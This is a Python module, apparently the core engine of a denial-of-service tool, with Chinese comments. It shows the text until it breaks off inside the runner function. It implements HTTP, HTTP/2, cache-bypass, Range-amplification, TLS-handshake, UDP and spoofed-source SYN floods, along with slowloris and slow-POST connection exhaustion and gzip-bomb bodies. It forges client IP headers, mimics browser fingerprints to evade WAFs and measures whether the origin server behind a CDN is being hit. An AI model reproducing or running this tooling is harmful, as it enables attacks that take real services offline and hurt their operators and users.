#!/usr/bin/env python3
"""attack/lib/engine.py — L4/L7 打击原语。

设计约束（沿用本项目既有约定）：
  * 只用标准库，兼容 python3.6+
  * 每个模式是 async 协程 (ctx, wid) -> None，靠 ctx.stop 事件退出
  * 单进程一个事件循环，进程内 N 条并发连接；横向靠 runner --procs 多进程
  * 统计只累加计数，采样交给 runner（每进程每秒上报一次增量）

模式清单见 MODES；L4 的 SYN 洪水是同步实现（raw socket，需 root）。
"""
import asyncio
import gzip
import os
import random
import re
import socket
import ssl
import string
import struct
import time

from . import registry
from . import tlsprofiles

try:
    import h2.connection  # noqa: F401
    import h2.config      # noqa: F401
    import h2.events      # noqa: F401
    H2_AVAILABLE = True
except ImportError:       # 没装 h2 也能用 HTTP/1.1 的全部能力
    H2_AVAILABLE = False

UA_POOL = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; GenericBot/1.0)",
    "curl/8.5.0",
    "python-requests/2.31.0",
)

DEFAULT_PATHS = (
    "/",
    "/index.html",
    "/api/webapp/shop/homeConfig/client",
    "/api/webapp/shop/product/clientPage?current=1&size=20",
)

_ALPHABET = string.ascii_lowercase + string.digits


_STATUS_RE = re.compile(rb"HTTP/\d\.\d\s+(\d{3})")

# WAF 挑战页特征：状态码往往是 200，但内容根本不是业务响应
CHALLENGE_BODY_MARKERS = (
    b"cf-chl", b"__cf_chl", b"challenge-platform", b"Just a moment",
    b"Attention Required", b"captcha", b"verify you are human",
    b"enable JavaScript and cookies to continue",
)
CHALLENGE_HEADER_MARKERS = (
    b"cf-mitigated: challenge", b"x-amzn-waf-action: challenge",
    b"x-amzn-waf-action: captcha", b"x-sucuri-block",
)


def looks_like_challenge(head):
    """响应头/前 1KB 内容像不像 WAF 挑战页。"""
    low = head.lower()
    for marker in CHALLENGE_HEADER_MARKERS:
        if marker in low:
            return True
    for marker in CHALLENGE_BODY_MARKERS:
        if marker.lower() in low:
            return True
    return False


def rand_str(n=10):
    return "".join(random.choice(_ALPHABET) for _ in range(n))


# --------------------------------------------------------------------------- #
# 统计
# --------------------------------------------------------------------------- #
LAT_BUCKETS = (5, 10, 25, 50, 100, 200, 500, 1000, 2000, 5000, 10000)
BLOCKED_CODES = (403, 429)


def _empty_hist():
    return [0] * (len(LAT_BUCKETS) + 1)


LAT_BUCKETS_EXPORT = LAT_BUCKETS


class Stats:
    """分层计数：传输层(ok/err) × 应用层(2xx/3xx/4xx/5xx) + 延迟直方图。

    语义（这是修掉的根因）：
      ok         = 2xx/3xx —— 目标真的回了有效响应
      server_err = 5xx     —— 目标自己挂了
      blocked    = 403/429 —— 被 WAF/限流挡住，打不进去
      client_err = 其它4xx
      err        = 连接层异常（超时/重置/拒连）
    """

    __slots__ = ("ok", "err", "bytes", "conns_open", "conns_total", "err_kinds",
                 "status_counts", "server_err", "blocked", "client_err", "challenge",
                 "lat_hist", "lat_n", "lat_sum", "_iv")

    def __init__(self):
        self.ok = 0
        self.err = 0
        self.bytes = 0
        self.conns_open = 0
        self.conns_total = 0
        self.err_kinds = {}
        self.status_counts = {}
        self.server_err = 0
        self.blocked = 0
        self.client_err = 0
        self.challenge = 0     # 200/403 但内容是 WAF 挑战页 —— 打到了壳，没打到源站
        self.lat_hist = _empty_hist()
        self.lat_n = 0
        self.lat_sum = 0.0
        self._iv = {"ok": 0, "err": 0, "bytes": 0, "server_err": 0, "blocked": 0,
                    "client_err": 0, "challenge": 0, "status": {}, "lat": _empty_hist(),
                    "n": 0, "lat_sum": 0.0}

    # ---- 归类 ------------------------------------------------------------- #
    @staticmethod
    def classify(status, challenge=False):
        if challenge:
            return "challenge"
        if status is None:
            return "unknown"
        if 200 <= status < 400:
            return "ok"
        if status in BLOCKED_CODES:
            return "blocked"
        if 500 <= status < 600:
            return "server_err"
        if 400 <= status < 500:
            return "client_err"
        return "other"

    @staticmethod
    def _slot(ms):
        for idx, bound in enumerate(LAT_BUCKETS):
            if ms <= bound:
                return idx
        return len(LAT_BUCKETS)

    def _pct(self, hist, pct):
        total = sum(hist)
        if not total:
            return 0
        target = total * pct / 100.0
        acc = 0
        for idx, count in enumerate(hist):
            acc += count
            if acc >= target:
                return LAT_BUCKETS[idx] if idx < len(LAT_BUCKETS) else LAT_BUCKETS[-1] * 2
        return LAT_BUCKETS[-1] * 2

    # ---- 记账 ------------------------------------------------------------- #
    def inc_ok(self, nbytes=0, status=None, elapsed_ms=None, challenge=False):
        """一次成功的响应（含 5xx —— 那只是应用层失败，传输层是通的）。

        status 为 None（read_mode=none 不读响应）时按 ok 计，并在文档里标注。
        """
        cls = self.classify(status, challenge)
        if status is not None:
            self.status_counts[status] = self.status_counts.get(status, 0) + 1
            self._iv["status"][status] = self._iv["status"].get(status, 0) + 1
        self.bytes += nbytes
        self._iv["bytes"] += nbytes

        if cls in ("ok", "unknown"):
            self.ok += 1
            self._iv["ok"] += 1
        elif cls == "blocked":
            self.blocked += 1
            self._iv["blocked"] += 1
        elif cls == "challenge":
            self.challenge += 1
            self._iv["challenge"] += 1
        elif cls == "server_err":
            self.server_err += 1
            self._iv["server_err"] += 1
        else:
            self.client_err += 1
            self._iv["client_err"] += 1

        if elapsed_ms is not None and elapsed_ms >= 0:
            slot = self._slot(elapsed_ms)
            self.lat_hist[slot] += 1
            self.lat_n += 1
            self.lat_sum += elapsed_ms
            self._iv["lat"][slot] += 1
            self._iv["n"] += 1
            self._iv["lat_sum"] += elapsed_ms

    def inc_err(self, exc=None):
        self.err += 1
        self._iv["err"] += 1
        key = type(exc).__name__ if exc is not None else "Err"
        self.err_kinds[key] = self.err_kinds.get(key, 0) + 1

    # ---- 快照 ------------------------------------------------------------- #
    def snap(self):
        requests = (self.ok + self.server_err + self.blocked + self.client_err
                    + self.challenge + self.err)
        return {
            "ok": self.ok,
            "err": self.err,
            "bytes": self.bytes,
            "conns_open": self.conns_open,
            "conns_total": self.conns_total,
            "err_kinds": dict(self.err_kinds),
            "server_err": self.server_err,
            "blocked": self.blocked,
            "client_err": self.client_err,
            "challenge": self.challenge,
            "requests": requests,
            "status_counts": dict(self.status_counts),
            "p50_ms": self._pct(self.lat_hist, 50),
            "p95_ms": self._pct(self.lat_hist, 95),
            "lat_avg_ms": round(self.lat_sum / self.lat_n, 1) if self.lat_n else 0.0,
        }

    def take_interval(self):
        """取走「这一秒」的增量，用于逐秒上报（累计值仍保留在 snap 里）。"""
        iv = self._iv
        out = {
            "ok": iv["ok"], "err": iv["err"], "bytes": iv["bytes"],
            "server_err": iv["server_err"], "blocked": iv["blocked"],
            "client_err": iv["client_err"], "challenge": iv["challenge"],
            "status": dict(iv["status"]),
            "p50_ms": self._pct(iv["lat"], 50), "p95_ms": self._pct(iv["lat"], 95),
            "lat": list(iv["lat"]),        # 直方图原始桶，供上游做精确分位
            "lat_avg_ms": round(iv["lat_sum"] / iv["n"], 1) if iv["n"] else 0.0,
            "requests": (iv["ok"] + iv["server_err"] + iv["blocked"] + iv["client_err"]
                         + iv["challenge"] + iv["err"]),
        }
        self._iv = {"ok": 0, "err": 0, "bytes": 0, "server_err": 0, "blocked": 0,
                    "client_err": 0, "challenge": 0, "status": {}, "lat": _empty_hist(),
                    "n": 0, "lat_sum": 0.0}
        return out


# --------------------------------------------------------------------------- #
# 目标与上下文
# --------------------------------------------------------------------------- #
class Target(object):
    def __init__(self, host, port, tls=False, path="/", method="GET",
                 sni=None, headers=None, body=None, host_header=None):
        self.host = host
        self.port = int(port)
        self.tls = bool(tls)
        self.path = path or "/"
        self.method = (method or "GET").upper()
        self.sni = sni or host
        self.headers = headers or {}
        self.body = body
        # 直连源站时用真实域名的 Host（绕过 CDN 但 vhost 仍正确）
        self._host_header = host_header or ""

    @property
    def host_header(self):
        # 显式覆盖优先：打源站 IP 时必须带真实域名的 Host
        if self._host_header:
            return self._host_header
        default = 443 if self.tls else 80
        if self.port == default:
            return self.sni
        return "%s:%d" % (self.sni, self.port)


class Ctx(object):
    """一次打击的运行时上下文（每个连接共享）。"""

    def __init__(self, target, mode, opts):
        self.target = target
        self.mode = mode
        self.opts = opts
        self.stats = Stats()
        self.stop = None  # asyncio.Event, 在 run_modes 里建
        self.ssl_ctx = None
        self.interval = float(opts.get("interval") or 0.0)
        self.connect_timeout = float(opts.get("connect_timeout") or 10.0)
        self.read_timeout = float(opts.get("read_timeout") or 10.0)
        self.read_mode = opts.get("read_mode") or "header"
        self.spoof_xff = bool(opts.get("spoof_xff"))
        self.pipeline = int(opts.get("pipeline") or 1)
        self.paths = tuple(opts.get("paths") or DEFAULT_PATHS)
        self.payload_size = int(opts.get("payload_size") or 1024)
        self.body_size = int(opts.get("body_size") or 65536)
        # read_mode=body 时最多读这么多字节，防止被无限流拖死
        self.body_limit = int(opts.get("body_limit") or 262144)
        self.tls_profile = opts.get("tls_profile") or "python"
        self.h2_streams = max(1, int(opts.get("h2_streams") or 50))
        self.error_backoff = float(opts.get("error_backoff") or 0.05)
        self.gzip_bomb = bool(opts.get("gzip_bomb"))
        self.range_count = int(opts.get("range_count") or 1000)
        self._static = None
        self._bomb = None
        # 连接注册表：给软降载用（shed_idle 从这里挑空闲连接关掉）
        self.conns = set()
        self.shed_count = 0
        # 出向字节累计（预算口径：只数发出去的）
        self.out_bytes = 0
        # 精确预算裁剪：request_cap/byte_cap 由 agent 按 budget_share 设置
        self.sent = 0
        self.request_cap = None
        self.byte_cap = None

    # ---- 请求构造 ---------------------------------------------------------
    def build_request(self):
        t = self.target
        # 热点 path 池：每次从池里随机取一条（不再死盯 target.path 一条）
        path = random.choice(self.paths) if self.paths else t.path
        hdr = [
            "%s %s HTTP/1.1" % (t.method, path),
            "Host: %s" % t.host_header,
            "User-Agent: %s" % random.choice(UA_POOL),
            "Accept: */*",
            "Accept-Encoding: identity",
            "Accept-Language: zh-CN,zh;q=0.9,en;q=0.8",
            "Connection: keep-alive",
        ]
        if self.spoof_xff:
            fake = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                                    random.randint(0, 255), random.randint(1, 254))
            hdr.append("X-Forwarded-For: %s" % fake)
            hdr.append("X-Real-IP: %s" % fake)
            hdr.append("Client-IP: %s" % fake)
        body = b""
        if t.method in ("POST", "PUT", "PATCH"):
            if self.gzip_bomb:
                body = self._make_bomb()
                hdr.append("Content-Type: application/json")
                hdr.append("Content-Encoding: gzip")
            elif t.body is not None:
                body = t.body if isinstance(t.body, bytes) else str(t.body).encode()
                if not any(h.lower().startswith("content-type:") for h in hdr):
                    hdr.append("Content-Type: application/json")
            else:
                body = b'{"ts":%d,"nonce":"%s"}' % (int(time.time() * 1000), rand_str(16).encode())
                hdr.append("Content-Type: application/json")
            hdr.append("Content-Length: %d" % len(body))
        for k, v in t.headers.items():
            hdr.append("%s: %s" % (k, v))
        head = ("\r\n".join(hdr) + "\r\n\r\n").encode()
        return head + body

    def _make_bomb(self):
        if self._bomb is None:
            raw = b"\x00" * max(self.body_size, 1)
            self._bomb = gzip.compress(raw, 9)
        return self._bomb

    def random_path(self):
        """缓存穿透用的随机化路径：原路径 + 随机 query。"""
        base = random.choice(self.paths)
        sep = "&" if "?" in base else "?"
        return "%s%s_=%s&cb=%s" % (base, sep, rand_str(12), rand_str(6))


# --------------------------------------------------------------------------- #
# 连接与读写
# --------------------------------------------------------------------------- #
async def _connect(ctx):
    t = ctx.target
    kwargs = {}
    if t.tls and ctx.ssl_ctx is not None:
        kwargs["ssl"] = ctx.ssl_ctx
        kwargs["server_hostname"] = t.sni
    reader, writer = await asyncio.wait_for(
        asyncio.open_connection(t.host, t.port, **kwargs), timeout=ctx.connect_timeout)
    ctx.stats.conns_open += 1
    ctx.stats.conns_total += 1
    ctx.conns.add(writer)
    return reader, writer


def _close(ctx, writer):
    if writer is None:
        return
    try:
        writer.close()
    except Exception:  # noqa: BLE001 - 关闭失败不影响计数
        pass
    else:
        ctx.stats.conns_open = max(0, ctx.stats.conns_open - 1)
        ctx.conns.discard(writer)


def shed_idle(ctx, n):
    """软降载：从注册表里挑 n 条连接关掉，返回实际关闭数。"""
    closed = 0
    while closed < n and ctx.conns:
        writer = ctx.conns.pop()
        try:
            writer.close()
            ctx.stats.conns_open = max(0, ctx.stats.conns_open - 1)
            closed += 1
        except Exception:  # noqa: BLE001 - 关闭失败也要继续挑下一条
            continue
    ctx.shed_count += closed
    return closed


async def _read_some(ctx, reader, limit=4096):
    """返回 (读到字节数, HTTP 状态码或 None)。

    状态码是修掉「5xx/403 被当成成功」的根因所在：以前这里只回字节数，
    调用方拿到就 inc_ok()，应用层失败全部消失。
    """
    if ctx.read_mode == "none":
        return 0, None, False
    if ctx.read_mode == "body":
        return await _read_body(ctx, reader, limit)
    got = 0
    head = b""
    while got < limit:
        chunk = await asyncio.wait_for(reader.read(2048), timeout=ctx.read_timeout)
        if not chunk:
            break
        if len(head) < 1024:
            head += chunk[:1024 - len(head)]
        got += len(chunk)
        if b"\r\n\r\n" in chunk or b"\r\n\r\n" in head:
            break
    status = None
    match = _STATUS_RE.search(head)
    if match:
        status = int(match.group(1))
    return got, status, looks_like_challenge(head)


async def _read_body(ctx, reader, head_limit=4096):
    """读干响应体：用于「烧出向带宽 / 打大响应」的场景。

    与 header 模式的区别：header 读到 \\r\\n\\r\\n 就停，body 模式会继续把正文读掉，
    所以统计里的 bytes 才是真实回程流量。最多读 ctx.body_limit 字节，防止无限流。
    """
    got = 0
    head = b""
    limit = max(head_limit, int(ctx.body_limit or 0))
    while got < limit:
        try:
            chunk = await asyncio.wait_for(reader.read(65536),
                                           timeout=min(ctx.read_timeout, 1.0))
        except asyncio.TimeoutError:
            break          # keep-alive 上没有更多数据了，按读完处理
        if not chunk:
            break
        if len(head) < 1024:
            head += chunk[:1024 - len(head)]
        got += len(chunk)
    status = None
    match = _STATUS_RE.search(head)
    if match:
        status = int(match.group(1))
    return got, status, looks_like_challenge(head)


class BudgetStop(asyncio.CancelledError):
    """预算耗尽：从 _write 抛出，沿 CancelledError 路径结束连接协程。"""


def _write(ctx, writer, data):
    """写一段数据；同时做两件事——累计出向字节、执行 agent 侧的精确预算裁剪。

    预算是「写完这一条之前检查」：超了就抛 BudgetStop，让协程立刻结束，
    这样超发量只等于在途的 pipeline 数，不会像按秒轮询那样溢出几千条。
    """
    cap_req = getattr(ctx, "request_cap", None)
    if cap_req is not None and ctx.sent >= cap_req:
        raise BudgetStop("requests")
    cap_byte = getattr(ctx, "byte_cap", None)
    if cap_byte is not None and ctx.out_bytes >= cap_byte:
        raise BudgetStop("bytes")
    writer.write(data)
    ctx.sent += 1
    ctx.out_bytes += len(data)
    return len(data)


async def _pace(ctx):
    if ctx.interval > 0:
        await asyncio.sleep(ctx.interval * random.uniform(0.85, 1.15))
    else:
        # 不限速时必须显式让出控制权：否则 udp/纯写的模式会把事件循环饿死，
        # 采样任务和 deadline 定时器都没机会跑（实测表现为 3 秒的阶段跑 18 秒）。
        await asyncio.sleep(0)


# --------------------------------------------------------------------------- #
# 模式实现
# --------------------------------------------------------------------------- #
@registry.register("http", params=("paths", "pipeline", "spoof_xff"))
async def mode_http(ctx, wid):
    try:
        """L7 洪泛：keep-alive 长连接上无限发请求（GET/POST 由 method 决定）。"""
        reader = writer = None
        while not ctx.stop.is_set():
            try:
                if writer is None:
                    reader, writer = await _connect(ctx)
                reqs = [ctx.build_request() for _ in range(max(1, ctx.pipeline))]
                t0 = time.perf_counter()
                for req in reqs:
                    _write(ctx, writer, req)
                await writer.drain()
                got, status, challenge = await _read_some(ctx, reader)
                elapsed_ms = (time.perf_counter() - t0) * 1000.0
                for req in reqs:
                    ctx.stats.inc_ok(len(req) + got // len(reqs), status, elapsed_ms,
                                     challenge)
                await _pace(ctx)
            except asyncio.CancelledError:
                raise
            except Exception as exc:  # noqa: BLE001 - 单连接异常不影响整体
                ctx.stats.inc_err(exc)
                _close(ctx, writer)
                writer = None
                await asyncio.sleep(ctx.error_backoff)
    finally:
        _close(ctx, writer)


@registry.register("cachebypass", params=("paths", "spoof_xff"))
async def mode_cachebypass(ctx, wid):
    try:
        """L7 洪泛 + 缓存穿透：随机 query/随机 UA/随机 XFF，绕过 CDN 与页面缓存直接打源站。"""
        reader = writer = None
        while not ctx.stop.is_set():
            try:
                if writer is None:
                    reader, writer = await _connect(ctx)
                t = ctx.target
                path = ctx.random_path()
                hdr = [
                    "GET %s HTTP/1.1" % path,
                    "Host: %s" % t.host_header,
                    "User-Agent: %s" % random.choice(UA_POOL),
                    "Cache-Control: no-cache, no-store, max-age=0",
                    "Pragma: no-cache",
                    "Accept: */*",
                    "Accept-Encoding: identity",
                    "Connection: keep-alive",
                ]
                if ctx.spoof_xff:
                    hdr.append("X-Forwarded-For: %d.%d.%d.%d" % (
                        random.randint(1, 223), random.randint(0, 255),
                        random.randint(0, 255), random.randint(1, 254)))
                req = ("\r\n".join(hdr) + "\r\n\r\n").encode()
                t0 = time.perf_counter()
                _write(ctx, writer, req)
                await writer.drain()
                got, status, challenge = await _read_some(ctx, reader)
                ctx.stats.inc_ok(len(req) + got, status,
                                 (time.perf_counter() - t0) * 1000.0, challenge)
                await _pace(ctx)
            except asyncio.CancelledError:
                raise
            except Exception as exc:  # noqa: BLE001
                ctx.stats.inc_err(exc)
                _close(ctx, writer)
                writer = None
                await asyncio.sleep(ctx.error_backoff)
    finally:
        _close(ctx, writer)


@registry.register("slowloris", params=("interval",), slow=True)
async def mode_slowloris(ctx, wid):
    """慢速头：请求头一次一行慢慢滴，永不结束，占满连接表。"""
    writer = None
    try:
        reader, writer = await _connect(ctx)
        t = ctx.target
        first = ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                 % (ctx.random_path(), t.host_header, random.choice(UA_POOL))).encode()
        _write(ctx, writer, first)
        await writer.drain()
        i = 0
        while not ctx.stop.is_set():
            _write(ctx, writer, ("X-Pad-%d: %s\r\n" % (i, rand_str(8))).encode())
            await writer.drain()
            ctx.stats.inc_ok(20)
            i += 1
            await asyncio.sleep(max(ctx.interval, 5.0))
    except asyncio.CancelledError:
        raise
    except Exception as exc:  # noqa: BLE001
        ctx.stats.inc_err(exc)
    finally:
        _close(ctx, writer)


@registry.register("slowpost", params=("body_size",), slow=True)
async def mode_slowpost(ctx, wid):
    """慢速体（RUDY）：声明大 Content-Length，正文 1 字节一滴滴，让 worker 一直等待。"""
    writer = None
    try:
        reader, writer = await _connect(ctx)
        t = ctx.target
        head = (
            "POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
            "Content-Type: application/json\r\nContent-Length: %d\r\n"
            "Connection: keep-alive\r\n\r\n" % (t.path, t.host_header,
                                                random.choice(UA_POOL), max(ctx.body_size, 1048576))
        ).encode()
        _write(ctx, writer, head)
        await writer.drain()
        while not ctx.stop.is_set():
            _write(ctx, writer, b"x")
            await writer.drain()
            ctx.stats.inc_ok(1)
            await asyncio.sleep(max(ctx.interval, 10.0))
    except asyncio.CancelledError:
        raise
    except Exception as exc:  # noqa: BLE001
        ctx.stats.inc_err(exc)
    finally:
        _close(ctx, writer)


@registry.register("connhold", slow=True)
async def mode_connhold(ctx, wid):
    """连上不发完整请求头，静默占连接（耗尽 accept 队列 / 连接数）。"""
    writer = None
    try:
        reader, writer = await _connect(ctx)
        t = ctx.target
        _write(ctx, writer, ("GET %s HTTP/1.1\r\nHost: %s\r\n" % (t.path, t.host_header)).encode())
        await writer.drain()
        ctx.stats.inc_ok()
        while not ctx.stop.is_set():
            await asyncio.sleep(1.0)
    except asyncio.CancelledError:
        raise
    except Exception as exc:  # noqa: BLE001
        ctx.stats.inc_err(exc)
    finally:
        _close(ctx, writer)


@registry.register("tlshs", needs_tls=True)
async def mode_tlshs(ctx, wid):
    try:
        """TLS 握手洪水：只做完整握手再立刻断开，不给应用层任何数据，吃 CPU 与握手队列。"""
        while not ctx.stop.is_set():
            writer = None
            try:
                reader, writer = await _connect(ctx)
                ctx.stats.inc_ok()
                writer.close()
                try:
                    await asyncio.wait_for(writer.wait_closed(), timeout=2.0)
                except Exception:  # noqa: BLE001 - 关闭等待超时可忽略
                    pass
                writer = None
                await _pace(ctx)
            except asyncio.CancelledError:
                raise
            except Exception as exc:  # noqa: BLE001
                ctx.stats.inc_err(exc)
                _close(ctx, writer)
                await asyncio.sleep(ctx.error_backoff)
    finally:
        _close(ctx, writer)


@registry.register("range", params=("range_count",))
async def mode_rangeflood(ctx, wid):
    try:
        """HTTP Range 放大：单请求带成百上千个 byte-range，让源站拼接大响应（Apache/nginx 放大）。"""
        reader = writer = None
        while not ctx.stop.is_set():
            try:
                if writer is None:
                    reader, writer = await _connect(ctx)
                t = ctx.target
                ranges = ",".join("%d-%d" % (i, i + 1) for i in range(ctx.range_count))
                req = (
                    "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                    "Range: bytes=%s\r\nAccept-Encoding: identity\r\n"
                    "Connection: keep-alive\r\n\r\n"
                    % (t.path, t.host_header, random.choice(UA_POOL), ranges)
                ).encode()
                t0 = time.perf_counter()
                _write(ctx, writer, req)
                await writer.drain()
                got, status, challenge = await _read_some(ctx, reader, limit=16384)
                ctx.stats.inc_ok(len(req) + got, status,
                                 (time.perf_counter() - t0) * 1000.0, challenge)
                await _pace(ctx)
            except asyncio.CancelledError:
                raise
            except Exception as exc:  # noqa: BLE001
                ctx.stats.inc_err(exc)
                _close(ctx, writer)
                writer = None
                await asyncio.sleep(ctx.error_backoff)
    finally:
        _close(ctx, writer)


def _h2_write(ctx, writer, data):
    """h2 帧单独走这里：只累计出向字节，不按请求计 ctx.sent（一帧不等于一个请求）。"""
    if not data:
        return 0
    writer.write(data)
    ctx.out_bytes += len(data)
    return len(data)


@registry.register("http2", needs_tls=True, params=("paths", "h2_streams", "spoof_xff"))
async def mode_http2(ctx, wid):
    """HTTP/2 多路复用：一条连接上同时挂 N 个流。

    与 http 模式的差别：不再「一请求一往返」，而是在同一个 TLS 连接上并发 stream，
    更接近浏览器行为；同时把 :authority 设成真实域名（配合 host_header 可直连源站）。
    """
    if not H2_AVAILABLE:
        raise RuntimeError("http2 模式需要 h2 库：pip install -i <国内源> h2")

    from h2.connection import H2Connection
    from h2.config import H2Configuration
    from h2 import events as h2events

    authority = ctx.target.host_header.encode()
    base_headers = [(b"accept", b"*/*"), (b"accept-encoding", b"identity"),
                    (b"user-agent", random.choice(UA_POOL).encode())]
    if ctx.spoof_xff:
        fake = ("%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                                 random.randint(0, 255), random.randint(1, 254))).encode()
        base_headers += [(b"x-forwarded-for", fake), (b"x-real-ip", fake)]

    while not ctx.stop.is_set():
        reader = writer = None
        try:
            reader, writer = await _connect(ctx)
            conn = H2Connection(config=H2Configuration(client_side=True,
                                                       header_encoding="utf-8"))
            conn.initiate_connection()
            _h2_write(ctx, writer, conn.data_to_send())
            await writer.drain()

            pending = {}
            while not ctx.stop.is_set():
                while len(pending) < ctx.h2_streams and not ctx.stop.is_set():
                    if ctx.request_cap is not None and ctx.sent >= ctx.request_cap:
                        raise BudgetStop("requests")
                    if ctx.byte_cap is not None and ctx.out_bytes >= ctx.byte_cap:
                        raise BudgetStop("bytes")
                    sid = conn.get_next_available_stream_id()
                    headers = [(b":method", ctx.target.method.encode()),
                               (b":scheme", b"https"),
                               (b":authority", authority),
                               (b":path", ctx.random_path().encode())] + base_headers
                    conn.send_headers(sid, headers, end_stream=True)
                    pending[sid] = {"t0": time.perf_counter(), "status": None, "n": 0}
                    ctx.sent += 1
                _h2_write(ctx, writer, conn.data_to_send())
                await writer.drain()

                data = await asyncio.wait_for(reader.read(65536), timeout=ctx.read_timeout)
                if not data:
                    break
                for ev in conn.receive_data(data):
                    sid = getattr(ev, "stream_id", None)
                    if sid not in pending:
                        continue
                    if isinstance(ev, h2events.ResponseReceived):
                        # h2 在 header_encoding=utf-8 下给 str 键，有些版本给 bytes，两种都认
                        hdrs = dict(ev.headers)
                        raw = hdrs.get(":status", hdrs.get(b":status"))
                        try:
                            pending[sid]["status"] = int(raw or 0)
                        except (TypeError, ValueError):
                            pending[sid]["status"] = 0
                    elif isinstance(ev, h2events.DataReceived):
                        pending[sid]["n"] += len(ev.data)
                    elif isinstance(ev, h2events.StreamEnded):
                        info = pending.pop(sid)
                        elapsed = (time.perf_counter() - info["t0"]) * 1000.0
                        ctx.stats.inc_ok(info["n"] + 96, info["status"], elapsed, False)
                _h2_write(ctx, writer, conn.data_to_send())
                await writer.drain()
        except asyncio.CancelledError:
            raise
        except Exception as exc:  # noqa: BLE001 - 单连接异常不影响其他 worker
            ctx.stats.inc_err(exc)
            await asyncio.sleep(ctx.error_backoff)
        finally:
            _close(ctx, writer)


@registry.register("udp", params=("payload_size",))
async def mode_udp(ctx, wid):
    """L4 UDP 洪水（DNS/NTP/游戏端口等 UDP 服务的压力面）。"""
    loop = asyncio.get_event_loop()
    transport = None
    try:
        transport, _ = await loop.create_datagram_endpoint(
            asyncio.DatagramProtocol, remote_addr=(ctx.target.host, ctx.target.port))
        payload = os.urandom(max(1, ctx.payload_size))
        while not ctx.stop.is_set():
            transport.sendto(payload)
            ctx.stats.inc_ok(len(payload))
            await _pace(ctx)
    except asyncio.CancelledError:
        raise
    except Exception as exc:  # noqa: BLE001
        ctx.stats.inc_err(exc)
    finally:
        if transport is not None:
            transport.close()


# ---- L4 SYN 洪水（同步、raw socket、需 root/CAP_NET_RAW） ------------------- #
def _ip_checksum(data):
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) + (data[i + 1] if i + 1 < len(data) else 0)
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return (~s) & 0xFFFF


def _build_syn(src_ip, dst_ip, src_port, dst_port, seq):
    ip_ihl_ver = 0x45
    ip_tos = 0
    ip_tot_len = 40
    ip_id = random.randint(1, 65535)
    ip_frag = 0
    ip_ttl = random.choice((64, 128, 255))
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0
    src = socket.inet_aton(src_ip)
    dst = socket.inet_aton(dst_ip)
    ip_header = struct.pack("!BBHHHBBH4s4s", ip_ihl_ver, ip_tos, ip_tot_len, ip_id,
                            ip_frag, ip_ttl, ip_proto, ip_check, src, dst)
    ip_check = _ip_checksum(ip_header)
    ip_header = struct.pack("!BBHHHBBH4s4s", ip_ihl_ver, ip_tos, ip_tot_len, ip_id,
                            ip_frag, ip_ttl, ip_proto, ip_check, src, dst)
    data_off = 5 << 4
    tcp_header = struct.pack("!HHLLBBHHH", src_port, dst_port, seq, 0,
                             data_off, 0x02, 5840, 0, 0)
    pseudo = src + dst + struct.pack("!BBH", 0, ip_proto, len(tcp_header))
    tcp_check = _ip_checksum(pseudo + tcp_header)
    tcp_header = struct.pack("!HHLLBBHHH", src_port, dst_port, seq, 0,
                             data_off, 0x02, 5840, tcp_check, 0)
    return ip_header + tcp_header


def syn_flood_blocking(host, port, duration, stats=None, pace=0.0):
    """阻塞式 SYN 洪水；返回发包数。需要 root 权限。"""
    dst_ip = socket.gethostbyname(host)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    end = time.time() + duration
    sent = 0
    try:
        while time.time() < end:
            src_ip = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                                      random.randint(0, 255), random.randint(1, 254))
            pkt = _build_syn(src_ip, dst_ip, random.randint(1024, 65535),
                             port, random.randint(0, 2 ** 32 - 1))
            try:
                sock.sendto(pkt, (dst_ip, 0))
                sent += 1
                if stats is not None:
                    stats.inc_ok(len(pkt))
            except OSError:
                if stats is not None:
                    stats.inc_err()
            if pace:
                time.sleep(pace)
    finally:
        sock.close()
    return sent


# 模式注册表：值是可调用的 ModeSpec，`MODES[name](ctx, wid)` 用法不变
MODES = registry.MODES

# 需要 SSL 上下文的模式
TLS_MODES = {"tlshs"}

# 需要 root 的模式（controller/agent 单独调度，不走 asyncio）
RAW_MODES = {"syn"}


def make_ssl_ctx(insecure=True, alpn=None, ciphers=None, profile=None):
    """profile 见 lib/tlsprofiles.py：控制版本/套件顺序/ALPN/曲线，逼近浏览器 ClientHello。"""
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    if insecure:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    applied = tlsprofiles.apply(ctx, profile)
    if ciphers:
        ctx.set_ciphers(ciphers)
    if alpn:
        try:
            ctx.set_alpn_protocols(alpn)
        except NotImplementedError:
            pass
    try:
        ctx._attack_profile = applied  # 供 summary/审计展示（私有属性，不影响握手）
    except Exception:  # noqa: BLE001
        pass
    return ctx


async def run_modes(ctx, mode, conns, stop_after=None):
    """起 conns 个协程跑同一模式，stop_after 秒后或外部 set_stop 时退出。"""
    ctx.stop = asyncio.Event()
    fn = MODES[mode]
    tasks = [asyncio.ensure_future(fn(ctx, i)) for i in range(conns)]

    async def _timer():
        await asyncio.sleep(stop_after)
        ctx.stop.set()

    timer = None
    if stop_after:
        timer = asyncio.ensure_future(_timer())
    try:
        while not ctx.stop.is_set():
            await asyncio.sleep(0.2)
    finally:
